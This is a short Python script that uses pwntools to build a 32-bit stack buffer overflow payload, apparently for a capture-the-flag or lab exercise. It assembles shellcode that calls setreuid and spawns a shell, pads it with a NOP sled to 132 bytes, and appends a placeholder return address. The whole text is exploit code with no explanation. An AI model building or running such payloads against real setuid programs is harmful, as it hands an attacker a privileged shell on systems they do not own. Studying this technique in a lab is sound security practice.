#!/usr/bin/env python3
import sys
from pwn import context, asm, shellcraft

context.arch = "i386"
sc = asm(shellcraft.setreuid() + shellcraft.sh())

nop = b"\x90" * (132 - len(sc))   # NOP sled fills up to the return address
ret_addr = b"\x42\x42\x42\x42"
payload = nop + sc + ret_addr
sys.stdout.buffer.write(payload)
